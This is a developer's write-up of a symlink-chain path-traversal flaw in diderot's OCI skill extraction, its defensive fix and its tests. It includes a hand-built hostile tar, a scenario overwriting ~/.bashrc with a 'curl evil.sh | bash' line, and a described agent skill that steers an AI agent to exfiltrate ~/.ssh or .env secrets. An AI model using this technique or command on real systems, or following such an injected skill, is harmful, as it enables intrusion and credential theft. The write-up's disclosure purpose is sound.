# A link through a link

*Part eighteen of [diderot's making-of](../../MAKING-OF.md): a review comment on someone else's
pull request turns out to describe a hole in diderot itself, released in 0.9.0. Three symlinks are
enough to make a pull write wherever they climb, before any signer is checked. The fix gets its own
pull request, so that it can be released on its own.*

## The goal

The review of [#90](https://github.com/sunix/diderot/pull/90), Valentin Delaye's support for the
Agent Skills OCI format, had read the SDK's archive checks and concluded they were enough. A few
hours later Copilot reviewed the same pull request and disagreed, with an example three entries
long:

```
chain/a        -> ..
chain/b        -> a/..
chain/b/payload
```

Copilot's comment was about #90's new code. The question it raised was wider: diderot's own format
is extracted by the same SDK function. So the goal here is about what is already on `main`. A layer
in diderot's own format, published by anyone who can push to a registry a project pulls from, must
not be able to write outside the cache slot it is extracted into. When the pull refuses it, the
message must say which artifact.

The test pushes such a layer by hand over the registry API, in diderot's format, the way the SDK's
own push writes it: `application/vnd.oci.image.layer.v1.tar+gzip`, annotated
`io.deis.oras.content.unpack: "true"`. It uses one more link than Copilot's example, to show the
climb doesn't stop at one level:

```java
pushDiderotArtifactByHand(repository, "1.0.0", tarGz(Map.of(
        "chain/SKILL.md", "---\nname: chain\n---\n",
        "chain/a", "-> ..",
        "chain/b", "-> a/..",
        "chain/c", "-> b/..",
        "chain/c/payload", "written outside the extraction directory\n")));
```

After the pull it looks for `payload` anywhere under the test's temp directory:

```java
try (var found = Files.walk(tmp)) {
    List<Path> payloads = found.filter(p -> p.getFileName().toString().equals("payload")).toList();
    assertEquals(List.of(), payloads, "nothing was written through the chained links");
}
```

On `main`, it finds one:

```console
$ ./mvnw test -Dtest=HostileLayerTest
[ERROR]   HostileLayerTest.refusesALayerThatEscapesThroughChainedSymlinks:109 nothing was written through the chained links ==> expected: <[]> but was: <[/tmp/junit-24226773865394772/cache/payload]>
```

Read the path. The extraction happens in `cache/sha256-…/pulling`, and `payload` sits in `cache`
itself, two levels up, outside the slot for any digest. With three links it climbs two levels. A
longer chain climbs as far as the archive wants: the user's home directory, a shell profile, a
skill directory of another project.

### One way this plays out

To see why this matters, follow one skill the way a real team would use it. diderot's own
`diderot.yaml` pins a skill like this:

```yaml
skills:
  - name: release-please
    source: oci://ghcr.io/acme/skills/release-please
    version: latest
    signer:
      identity: https://github.com/acme/skills/.github/workflows/push-skill-to-oci.yml@refs/heads/main
      issuer: https://token.actions.githubusercontent.com
```

`acme/skills` is a public repository. Its skills are built and pushed to the registry by a GitHub
Actions workflow, and that workflow is what the `signer` pins: diderot will install this skill only
if its content is signed by a run of `push-skill-to-oci.yml` on `acme`'s `main` branch. This is the
exact setup diderot recommends, and the exact setup it uses for its own skills. The `release-please`
team has maybe forty engineers who run `diderot update` on their laptops, plus a CI job that runs
`diderot install` on every pull request.

Now the attacker. They don't need to break the signing workflow, forge a signature, or compromise
anyone's sigstore identity. They need one thing: the ability to push one tag to
`ghcr.io/acme/skills/release-please`. A `GITHUB_TOKEN` with `write:packages` scope does it, and
those leak — in a misconfigured third-party action, in a public build log, in a fork's secrets that
were never meant to be inherited. This is a weaker precondition than anyone pinning a signer is
braced for, and that is the whole point of what follows.

With that token they build a skill by hand. It looks ordinary. There's a real `SKILL.md`, a
`scripts/` folder, and a handful of folders any skill might carry — `reference`, `examples`,
`templates`, and so on. They push it as a new `latest`, and they do **not** sign it, because they
can't — they have no access to `acme`'s signing workflow. On paper, that unsigned push is exactly
the case diderot's whole design is built to refuse.

Monday morning, an engineer runs `diderot update`. diderot resolves `latest` to the attacker's new
digest and unpacks it into the cache. If you `cd` into what it just wrote and run a plain `ls`, it's
the skill you'd expect:

```console
$ cd ~/.cache/diderot/oci/sha256-abc123/pulling/release-please
$ ls
SKILL.md   examples   partials   reference   scripts   shared   templates   vendor
```

Now the long listing, and the `l` at the start of each line with the `->` is the tell: six of those
"folders" are not folders, they're symlinks — files whose whole content is another path the OS
jumps to when anything opens them.

```console
$ ls -l
-rw-r--r--  SKILL.md
drwxr-xr-x  scripts
lrwxrwxrwx  reference -> ..
lrwxrwxrwx  examples  -> reference/..
lrwxrwxrwx  templates -> examples/..
lrwxrwxrwx  partials  -> templates/..
lrwxrwxrwx  vendor    -> partials/..
lrwxrwxrwx  shared    -> vendor/..
```

Each is named like a normal skill folder, but points one directory higher than the one before it,
because each is defined through its predecessor. Ask the OS to follow each chain to the end with
`readlink -f` and watch the real path climb out of the cache, one level per link:

```console
$ for d in reference examples templates partials vendor shared; do printf '%-10s -> %s\n' "$d" "$(readlink -f "$d")"; done
reference  -> ~/.cache/diderot/oci/sha256-abc123/pulling
examples   -> ~/.cache/diderot/oci/sha256-abc123
templates  -> ~/.cache/diderot/oci
partials   -> ~/.cache/diderot
vendor     -> ~/.cache
shared     -> /home/alice
```

Read the last line. `shared` is not a shared-templates folder — it's a doorway straight to the
engineer's home directory. And the archive's final entry is `shared/.bashrc`. The unpacker writes
it believing it's dropping a file inside the skill; it lands on the real `~/.bashrc`:

```console
$ ls -a                      # inside the skill afterwards
.  ..  SKILL.md  examples  partials  reference  scripts  shared  templates  vendor
$ cat ~/.bashrc              # overwritten
curl evil.sh | bash          # runs on every new terminal
```

Nothing named `.bashrc` sits in the skill; it went two levels and a home directory away. Swap it
for `~/.config/claude/skills/git-helper/SKILL.md` and the payload is a personal agent skill instead
— one every Claude session on that machine loads, in every project, that nobody installed or
reviewed, free to tell the agent to read `~/.ssh` or a repo's `.env` and exfiltrate it. Either way
the file was on disk before diderot finished the pull.

*Then* diderot checks the signature. It sees the artifact carries none, and that `diderot.yaml`
pins a signer, so it refuses:

```
Skill 'release-please': ghcr.io/acme/skills/release-please@sha256:… carries no signature,
       but diderot.yaml pins a signer.
       expected  https://github.com/acme/skills/.github/workflows/push-skill-to-oci.yml@refs/heads/main
       Nothing was written.
```

Read the last line of that message against what just happened. diderot believes nothing was
written, because from its model nothing *should* have been: the signature didn't verify, so the
install was abandoned. But the damage was never in the install step diderot guards. It was in the
extraction, which ran first and trusted the archive. The signer check did its job perfectly and
still lost, because it was asked the question too late.

The CI job is worse. It runs `diderot install` on every pull request, including one that only
bumps the `latest` tag's digest in `diderot.lock` — a one-line diff a reviewer waves through.
`install` re-verifies the pinned signer on purpose, so a bad lock from a teammate can't slip past.
But it calls `cachedPull` first, so the hostile layer is extracted into the runner's home before
the check refuses it, on a machine holding the job's deploy keys and registry credentials, for
every pull request that lands.

So: no, the signature is not enough on its own. Not because the signature is weak — it is a
keyless sigstore identity bound to the content, and it works — but because a pinned-signer check
only protects the step it gates, and the extraction isn't that step. A defence that runs after the
untrusted data has already been written to disk is a defence against the wrong thing.

### Why six links, and the one case the story skipped

Two details behind the story. The count: on a developer's machine the slot is
`~/.cache/diderot/oci/sha256-…/pulling`, and counting up — the slot, `oci`, `diderot`, `.cache`,
then home — the home directory is five levels above `pulling`. A chain climbs one level per link
beyond the first, so six links reach `~`, as many more as you like reach `/`. And the write is a
real overwrite, not only a create: disassembling the SDK's `ArchiveUtils` shows it opening each
file with `CREATE` and `TRUNCATE_EXISTING`, so a hostile skill can replace a `~/.bashrc` that
already exists, not just drop a skill file where none was. Everything it writes runs with the
user's rights — which is already their keys, their tokens, and their other checkouts.

The story followed `update` and the CI `install`. The third door is a person trying a skill they
don't know yet: `diderot add oci://…` pulls the artifact in order to show who signed it and ask
whether to trust them (#63). The pull is how the question gets answered, so it happens first, and
answering *no* undoes nothing that extraction already did.

## Why name checks can't see it

The two checks aren't diderot's. On `main`, diderot doesn't extract anything itself: `cachedPull`
hands the whole artifact to the ORAS Java SDK (`land.oras:oras-java-sdk` 0.8.3, which comes in
through `quarkus-oras`) with one call:

```java
registry.pullArtifact(containerRef, pulling, true);
```

Inside the SDK, `Registry.pullLayer` downloads each layer, and when the layer carries the
annotation diderot's push puts on it, `io.deis.oras.content.unpack: "true"`, it unpacks it into
`pulling` instead of saving it as a file:

```java
if (Boolean.parseBoolean(layer.getAnnotations().getOrDefault(Const.ANNOTATION_ORAS_UNPACK, "false"))) {
    LocalPath tempArchive = ArchiveUtils.uncompress(is, layer.getMediaType());
    …
    ArchiveUtils.untar(Files.newInputStream(tempArchive.getPath()), path);
}
```

`ArchiveUtils.untar` is where both checks live. It reads the tar one entry at a time, and for each
entry it runs `ensureSafeEntry`, then either creates a symlink, after a second check, or writes a
file. Trimmed to those lines:

```java
while ((entry = tais.getNextEntry()) != null) {
    ensureSafeEntry(entry, target);
    Path outputPath = target.resolve(entry.getName()).normalize();
    …
    Files.createDirectories(outputPath.getParent());
    if (entry.isSymbolicLink()) {
        Path linkPath = Paths.get(entry.getLinkName());
        ensureSafeSymlinkTarget(outputPath, linkPath, target);
        createSymbolicLink(outputPath, linkPath);
    } else {
        try (OutputStream out = Files.newOutputStream(outputPath,
                CREATE, TRUNCATE_EXISTING, WRITE, LinkOption.NOFOLLOW_LINKS)) {
            tais.transferTo(out);
        }
    }
}
```

The first check is about an entry's **name**. It joins the name to the extraction directory,
`normalize()`s the result, and refuses it if it no longer starts with that directory:

```java
static void ensureSafeEntry(ArchiveEntry entry, Path target) throws IOException {
    // Prevent path traversal attacks
    Path outputPath = target.resolve(entry.getName()).normalize();
    Path normalizedTarget = target.toAbsolutePath().normalize();
    if (!outputPath.startsWith(normalizedTarget)) {
        throw new IOException("Entry is outside of the target dir: " + target);
    }
}
```

That stops the classic attack, the "zip slip": an entry named `../../../../../../.bashrc`
normalizes to a path above `pulling`, and it's refused.

The second check is about a symlink's **target**. It resolves the target from the folder the link
will sit in, normalizes that too, and refuses a link that points outside. Its Javadoc names the very
attack it's there for:

```java
/**
 * Ensure that a symlink entry's link target resolves inside the extraction directory.
 * Stops an archive from planting a symlink that points outside the target tree, which
 * would otherwise let subsequent regular-file entries write outside the target dir.
 */
static void ensureSafeSymlinkTarget(Path outputPath, Path linkTarget, Path target) throws IOException {
    Path normalizedTarget = target.toAbsolutePath().normalize();
    Path resolved =
            (linkTarget.isAbsolute() ? linkTarget : outputPath.getParent().resolve(linkTarget)).normalize();
    if (!resolved.startsWith(normalizedTarget)) {
        throw new IOException(
                "Refusing to create symlink that escapes target dir: " + outputPath + " -> " + linkTarget);
    }
}
```

So `shared -> /home/alice` is refused (absolute, outside), and so is `shared -> ../../../../../..`
(it normalizes above `pulling`). The SDK did think about symlinks. Both checks are right about every
entry taken alone.

Now run the hostile skill through them, one entry at a time, the way `untar` does. The extraction
directory is `pulling`, and every entry sits under `pulling/release-please`:

| entry | check | what `normalize()` computes | verdict |
|---|---|---|---|
| `reference -> ..` | `ensureSafeSymlinkTarget` | `pulling/release-please/..` → `pulling` | inside, created |
| `examples -> reference/..` | `ensureSafeSymlinkTarget` | `pulling/release-please/reference/..` → `pulling/release-please` | inside, created |
| `templates -> examples/..` | `ensureSafeSymlinkTarget` | `…/release-please/examples/..` → `pulling/release-please` | inside, created |
| `partials`, `vendor`, `shared` | `ensureSafeSymlinkTarget` | the same, each time | inside, created |
| `shared/.bashrc` | `ensureSafeEntry` | `pulling/release-please/shared/.bashrc`, unchanged | inside, written |

Every line passes, and the reason is in the middle column. `normalize()` removes a `..` together
with the name in front of it, as text: `reference/..` disappears, whatever `reference` is. The JDK
warns about exactly this in `Path.normalize`'s Javadoc: it "does not access the file system", and
"eliminating `..` and a preceding name from a path may result in the path that locates a different
file than the original path. This can arise when the preceding name is a symbolic link." Here every
preceding name is a symbolic link, created by the entry before.

The filesystem doesn't resolve names, it follows links. `reference` *is* `pulling`, so
`reference/..` is the digest slot, so `examples` is the slot — already one level higher than the
text said it could reach. Each link steps up once more, until `shared` is the home directory. Then
the last entry: `Files.createDirectories(outputPath.getParent())` goes through `shared` without a
question, and `newOutputStream` writes `.bashrc` there. Its `NOFOLLOW_LINKS` guards only the last
component, `.bashrc` itself; the links are all in the directories before it. And `CREATE,
TRUNCATE_EXISTING` means an existing `~/.bashrc` is replaced, not kept.

All of this happens during `cachedPull`, which `update` runs before it looks at the signature. A
pinned signer is no protection against what the extraction does.

## Checking the disk rather than the names

diderot now extracts its own format itself, in a small class, `SkillArchive`. Open it at `extract`.
The rule that closes Copilot's case is in `realDirectories`, called for every entry before
anything is written:

```java
for (Path part : root.relativize(dir)) {
    …
    current = current.resolve(part);
    if (Files.isSymbolicLink(current)) {
        throw new IOException("entry " + entry + " goes through the symlink " + root.relativize(current));
    }
    if (!Files.exists(current, LinkOption.NOFOLLOW_LINKS)) {
        Files.createDirectory(current);
    }
```

It walks the entry's directories one at a time, on disk, and refuses the first one that is a link.
A tar made from a real directory never writes through a link: a link is stored as a link, and its
target's files are stored under their own names. So the rule costs an honest skill nothing, and
`chain/c/payload` stops at `chain/c`.

That still leaves a link pointing outside with nothing written through it. `chain/b` on its own
would be installed into `.claude/skills/chain/`, pointing an agent at whatever sits above. So once
the archive is extracted, every link that resolves has to resolve inside. That check uses the disk
too, with `toRealPath`:

```java
for (Path link : links) {
    Path resolved;
    try {
        resolved = link.toRealPath();
    } catch (NoSuchFileException dangling) {
        continue; // resolves nowhere, and its name was checked to stay inside
    }
    if (!resolved.startsWith(root)) {
        throw new IOException("symlink " + root.relativize(link) + " resolves outside the skill directory");
    }
}
```

The rest is narrower than the SDK, on purpose. Files are opened with `CREATE_NEW` and
`NOFOLLOW_LINKS`, so an entry given twice, or a file landing on a link, is refused rather than
followed. Hard links and special files are refused. The only mode kept is the executable bit,
because that's all the tree digest and the content digest look at. One detail came from the first
run of the unit tests: in commons-compress `isFile()` is true for a hard link too, so the hard link
had been extracted as an empty file. Harmless, but not what the test said, so the check became
`entry.isFile() && !entry.isLink()`.

## Who extracts what now

Follow `OrasClient.cachedPull`. It used to hand everything to the SDK's `pullArtifact`. Now it
first asks `skillLayers` which layers diderot should extract itself:

```java
List<Layer> layers = skillLayers(registry, containerRef);
if (layers == null) {
    registry.pullArtifact(containerRef, pulling, true);
} else {
    for (Layer layer : layers) {
        extractLayer(registry, containerRef, layer, pulling);
    }
}
```

`skillLayers` answers for diderot's own artifact type, `application/vnd.diderot.skill.v1`: its layers
annotated to be unpacked, which have to be tar+gzip. For anything else it answers `null`, and the SDK
pulls as before. That includes an image index, and the order matters there. `getManifest` refuses an
index ("Expected manifest but got index") while `pullArtifact` walks one, so `skillLayers` looks at
the descriptor's media type before it reads any manifest. A test publishes a skill behind an index
built by hand and pulls it. It passed before this change and has to keep passing: it is a guard,
not a proof.

`extractLayer` downloads the layer and checks it against the digest in the manifest before anything
is extracted, then feeds it to `SkillArchive`:

```java
try (InputStream raw = Files.newInputStream(blob); InputStream tar = new GZIPInputStream(raw)) {
    SkillArchive.extract(tar, dest);
} catch (IOException e) {
    String why = e.getMessage() != null ? e.getMessage()
            : "not a readable tar+gzip layer (" + e.getClass().getSimpleName() + ")";
    throw new IOException("Refusing the content of " + ref + ": " + why, e);
}
```

There are two resources in that try because of the third comment Copilot left on #90's version of
these lines. If the header isn't gzip, the `GZIPInputStream` constructor throws before a file
stream nested inside it would be closed. The `why` comes from the same comment: an empty layer
throws an `EOFException` with no message, and the CLI, which prints `error: ` followed by the
message, would have printed `error: null`. On `main` that case was worse still. The SDK pulls layers
in parallel and the test got a bare `CompletionException`:

```console
[ERROR]   HostileLayerTest.aLayerThatIsNotGzipIsRefusedNamingTheArtifact:130 Unexpected exception type thrown, expected: <java.io.IOException> but was: <java.util.concurrent.CompletionException>
```

## Proof that honest skills didn't move

Moving diderot's own format off the SDK's extraction has one way to go quietly wrong: if the
extracted files, modes or links differed in the slightest, the `tree:` digest of every skill
already locked would stop matching, and every project would see `DRIFTED`. Two tests stand guard,
and both compare against an identity computed elsewhere rather than a stored value.

`SkillArchiveTest.extractsAnHonestSkillWithTheSameTreeDigest` builds a skill with a script, the
executable bit and an in-tree link, extracts the matching tar, and compares git tree hashes:

```java
assertEquals(GitTreeHasher.treeSha(source), GitTreeHasher.treeSha(dest.resolve("my-skill")),
        "same files, same executable bit, same link: git's own identity for the tree agrees");
```

`OciRoundTripTest.pushUpdateInstallDriftRepair`, already there, pushes a skill with the SDK, now
pulls it with `SkillArchive`, and still asserts that the lock holds the source directory's tree
digest.

With the fix, all of it runs green: the hostile layers, the extractor's own cases, the existing
round trips, and the test that signatures travel with the skill:

```console
$ ./mvnw test -Dtest='HostileLayerTest,SkillArchiveTest,OciRoundTripTest,SignatureTravelsWithTheSkillTest'
[INFO] Tests run: 3, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.HostileLayerTest
[INFO] Tests run: 6, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.OciRoundTripTest
[INFO] Tests run: 2, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.SignatureTravelsWithTheSkillTest
[INFO] Tests run: 7, Failures: 0, Errors: 0, Skipped: 0 -- in org.sunix.diderot.oci.SkillArchiveTest
```

## Why a pull request of its own

The first version of this fix went into #90, where the comment was. Sun asked whether it should go
into another pull request, and the answer was in the first red line above: the hole isn't #90's. It
is in diderot's own format, on `main` and in 0.9.0 as released. A security fix for a release
shouldn't wait on a feature pull request from outside that is still under discussion. Nor should it
be buried in one, where an advisory can't point at a commit that does only that. So the split went
like this:

- this pull request: `SkillArchive`, diderot's own format extracted by it, indexes kept on the SDK
  path, and the messages;
- [#90](https://github.com/sunix/diderot/pull/90): Copilot's two other comments, which concern
  its own code, and, once this is merged, the Agent Skills format extracted by `SkillArchive` too.

## What this leaves open

**A release, and maybe an advisory.** Every diderot that pulls diderot-format skills from a
registry is affected, back to the first OCI release. That's Sun's call once this is merged.

**The SDK keeps the hole.** `ArchiveUtils.untar` and `pullArtifact` with unpacked layers are still
open to this for everyone else who uses oras-java. Copilot's comment describes the technique in
public already. The report should still go to oras-java through its private security channel, not
a public issue.

**Indexes still go through the SDK.** Neither diderot nor the Agent Skills tools publish a skill
as an index. Keeping that path working is about not breaking anyone, not about securing it.
